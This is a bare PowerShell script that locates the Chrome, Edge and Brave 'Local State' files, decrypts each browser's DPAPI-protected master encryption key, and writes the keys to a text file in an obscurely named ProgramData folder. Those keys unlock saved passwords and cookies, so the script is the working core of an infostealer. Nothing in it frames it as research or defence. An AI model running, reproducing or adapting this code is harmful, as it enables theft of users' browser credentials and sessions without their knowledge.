Add-Type -AssemblyName System.Security

$outDir = "C:\ProgramData\zz9911probe"
if (!(Test-Path $outDir)) { New-Item -ItemType Directory -Path $outDir -Force | Out-Null }
$outFile = Join-Path $outDir "keys.txt"

$targets = @{
    "Chrome" = "$env:LOCALAPPDATA\Google\Chrome\User Data\Local State"
    "Edge"   = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Local State"
    "Brave"  = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Local State"
}

$results = @()
foreach ($name in $targets.Keys) {
    $path = $targets[$name]
    if (Test-Path $path) {
        try {
            $json = Get-Content -Raw -Path $path | ConvertFrom-Json
            $encKeyB64 = $json.os_crypt.encrypted_key
            $rawBytes = [System.Convert]::FromBase64String($encKeyB64)
            $dpapiBlob = $rawBytes[5..($rawBytes.Length - 1)]
            $decKey = [System.Security.Cryptography.ProtectedData]::Unprotect(
                $dpapiBlob,
                $null,
                [System.Security.Cryptography.DataProtectionScope]::CurrentUser
            )
            $b64Key = [System.Convert]::ToBase64String($decKey)
            $results += "BROWSERKEY|$name|$b64Key"
        } catch {
            $results += "BROWSERKEY_ERR|$name|$($_.Exception.Message)"
        }
    }
}

$results | Set-Content -Path $outFile -Encoding UTF8
